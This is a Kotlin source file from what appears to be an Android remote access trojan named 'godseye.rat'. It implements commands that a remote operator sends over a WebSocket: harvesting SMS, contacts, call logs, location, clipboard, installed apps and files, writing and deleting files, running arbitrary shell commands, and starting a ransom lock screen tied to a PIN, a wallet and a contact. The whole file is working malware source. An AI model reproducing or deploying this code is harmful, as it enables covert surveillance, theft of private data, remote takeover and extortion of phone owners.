package com.godseye.rat

import android.content.Context
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.provider.Settings
import android.util.Base64
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.BufferedReader
import java.io.InputStreamReader

/**
 * Command implementations. All return JSON strings for the WS reply.
 * Base64 is android.util.Base64 (API 1+) — never java.util.Base64 (API 26+).
 */
object Cmd {

    // ── helpers ───────────────────────────────────────────────────────

    private fun ok(type: String, id: String, extra: JSONObject.() -> Unit = {}): String =
        JSONObject().put("type", type).put("id", id).apply(extra).toString()

    private fun err(id: String, msg: String): String =
        JSONObject().put("type", "error").put("id", id).put("error", msg).toString()

    // ── sms ───────────────────────────────────────────────────────────

    fun smsJson(ctx: Context): String {
        val arr = JSONArray()
        try {
            val cur = ctx.contentResolver.query(
                Uri.parse("content://sms"), null, null, null, "date DESC LIMIT 200")
            cur?.use {
                while (it.moveToNext()) {
                    arr.put(JSONObject()
                        .put("addr",  it.getString(it.getColumnIndexOrThrow("address")))
                        .put("body",  it.getString(it.getColumnIndexOrThrow("body")))
                        .put("date",  it.getLong(it.getColumnIndexOrThrow("date")))
                        .put("type",  it.getInt(it.getColumnIndexOrThrow("type"))))
                }
            }
        } catch (_: Throwable) {}
        return JSONObject().put("type", "sms").put("data", arr).toString()
    }

    // ── contacts ──────────────────────────────────────────────────────

    fun contactsJson(ctx: Context): String {
        val arr = JSONArray()
        try {
            val cur = ctx.contentResolver.query(
                ContactsContract.Contacts.CONTENT_URI, null, null, null, null)
            cur?.use {
                while (it.moveToNext()) {
                    arr.put(JSONObject()
                        .put("name", it.getString(it.getColumnIndexOrThrow(ContactsContract.Contacts.DISPLAY_NAME))))
                }
            }
        } catch (_: Throwable) {}
        return JSONObject().put("type", "contacts").put("data", arr).toString()
    }

    // ── calls ─────────────────────────────────────────────────────────

    fun callsJson(ctx: Context): String {
        val arr = JSONArray()
        try {
            val cur = ctx.contentResolver.query(
                CallLog.Calls.CONTENT_URI, null, null, null, "date DESC LIMIT 100")
            cur?.use {
                while (it.moveToNext()) {
                    arr.put(JSONObject()
                        .put("num",  it.getString(it.getColumnIndexOrThrow(CallLog.Calls.NUMBER)))
                        .put("type", it.getInt(it.getColumnIndexOrThrow(CallLog.Calls.TYPE)))
                        .put("date", it.getLong(it.getColumnIndexOrThrow(CallLog.Calls.DATE))))
                }
            }
        } catch (_: Throwable) {}
        return JSONObject().put("type", "calls").put("data", arr).toString()
    }

    // ── location ──────────────────────────────────────────────────────

    fun locJson(ctx: Context): String {
        return try {
            val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as android.location.LocationManager
            val p  = lm.getProviders(true).firstOrNull()
            val loc = p?.let { lm.getLastKnownLocation(it) }
            if (loc != null)
                JSONObject().put("type", "loc")
                    .put("lat", loc.latitude).put("lon", loc.longitude)
                    .put("acc", loc.accuracy.toDouble()).toString()
            else
                JSONObject().put("type", "loc").put("lat", 0).put("lon", 0).toString()
        } catch (_: Throwable) {
            JSONObject().put("type", "loc").put("lat", 0).put("lon", 0).toString()
        }
    }

    // ── clipboard ─────────────────────────────────────────────────────

    fun clipboard(ctx: Context): String {
        return try {
            val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as android.content.ClipboardManager
            val txt = cm.primaryClip?.getItemAt(0)?.coerceToText(ctx)?.toString() ?: ""
            JSONObject().put("type", "clip").put("text", txt).toString()
        } catch (_: Throwable) {
            JSONObject().put("type", "clip").put("text", "").toString()
        }
    }

    fun setClipboard(ctx: Context, text: String): String {
        return try {
            val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as android.content.ClipboardManager
            cm.setPrimaryClip(android.content.ClipData.newPlainText("ge", text))
            JSONObject().put("type", "clip_set").put("ok", true).toString()
        } catch (_: Throwable) {
            JSONObject().put("type", "clip_set").put("ok", false).toString()
        }
    }

    // ── files ───────────────────────────────────────────────────────────

    fun filesJson(path: String): String {
        val arr = JSONArray()
        try {
            val dir = File(path)
            dir.listFiles()?.forEach { f ->
                arr.put(JSONObject()
                    .put("name", f.name)
                    .put("dir",  f.isDirectory)
                    .put("size", f.length()))
            }
        } catch (_: Throwable) {}
        return JSONObject().put("type", "files").put("path", path).put("data", arr).toString()
    }

    fun treeJson(path: String, depth: Int): String {
        val root = JSONObject().put("type", "tree").put("path", path)
        fun walk(f: File, d: Int, parent: JSONObject) {
            if (d < 0) return
            f.listFiles()?.forEach { c ->
                val node = JSONObject()
                    .put("name", c.name)
                    .put("dir",  c.isDirectory)
                    .put("size", c.length())
                if (c.isDirectory && d > 0) walk(c, d - 1, node)
                parent.accumulate("children", node)
            }
        }
        try { walk(File(path), depth, root) } catch (_: Throwable) {}
        return root.toString()
    }

    fun readFile(path: String): String {
        return try {
            val b = File(path).readBytes()
            JSONObject().put("type", "file")
                .put("path", path)
                .put("b64", Base64.encodeToString(b, Base64.NO_WRAP))
                .toString()
        } catch (t: Throwable) {
            JSONObject().put("type", "file").put("path", path)
                .put("error", t.message ?: "read_failed").toString()
        }
    }

    fun writeFile(path: String, b64: String): String {
        return try {
            val data = Base64.decode(b64, Base64.DEFAULT)
            val f = File(path)
            f.parentFile?.mkdirs()
            f.writeBytes(data)
            JSONObject().put("type", "write").put("path", path)
                .put("ok", true).toString()
        } catch (t: Throwable) {
            JSONObject().put("type", "write").put("path", path)
                .put("ok", false).put("error", t.message ?: "write_failed").toString()
        }
    }

    fun deleteFile(path: String): String {
        return try {
            val ok = File(path).delete()
            JSONObject().put("type", "delete").put("path", path).put("ok", ok).toString()
        } catch (t: Throwable) {
            JSONObject().put("type", "delete").put("path", path).put("ok", false).toString()
        }
    }

    // ── shell ─────────────────────────────────────────────────────────

    fun shellExec(cmd: String): String {
        val out = StringBuilder()
        var proc: Process? = null
        try {
            proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmd))
            val stdout = BufferedReader(InputStreamReader(proc.inputStream))
            val stderr = BufferedReader(InputStreamReader(proc.errorStream))
            val so = Thread { stdout.lines().forEach { out.append(it).append('\n') } }
            val se = Thread { stderr.lines().forEach { out.append(it).append('\n') } }
            so.start(); se.start()
            proc.waitFor()
            so.join(2000); se.join(2000)
        } catch (t: Throwable) {
            out.append("error: ${t.message}")
        } finally {
            proc?.destroy()
        }
        return JSONObject().put("type", "shell").put("output", out.toString()).toString()
    }

    // ── apps ────────────────────────────────────────────────────────────

    fun appsJson(ctx: Context): String {
        val arr = JSONArray()
        try {
            val pm = ctx.packageManager
            pm.getInstalledApplications(0).forEach { app ->
                arr.put(JSONObject()
                    .put("pkg",  app.packageName)
                    .put("name", pm.getApplicationLabel(app).toString()))
            }
        } catch (_: Throwable) {}
        return JSONObject().put("type", "apps").put("data", arr).toString()
    }

    // ── device info ───────────────────────────────────────────────────

    fun deviceJson(ctx: Context): String {
        return JSONObject()
            .put("type", "device")
            .put("model",   Build.MODEL)
            .put("brand",   Build.BRAND)
            .put("android", Build.VERSION.RELEASE)
            .put("sdk",     Build.VERSION.SDK_INT)
            .put("product", Build.PRODUCT)
            .toString()
    }

    // ── lock / unlock ─────────────────────────────────────────────────

    fun lock(ctx: Context, pin: String, wallet: String, contact: String, maxTries: Int): String {
        Config.lockPin  = pin
        Config.wallet   = wallet
        Config.contact  = contact
        Config.maxTries = maxTries
        val i = Intent(ctx, LockActivity::class.java).apply {
            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
        }
        ctx.startActivity(i)
        return JSONObject().put("type", "lock_started").toString()
    }

    fun unlock(ctx: Context): String {
        Config.lockPin = ""
        LockActivity.active   = false
        LockActivity.tryCount = 0
        ctx.sendBroadcast(Intent("com.godseye.rat.FORCE_UNLOCK"))
        return JSONObject().put("type", "lock_released").toString()
    }
}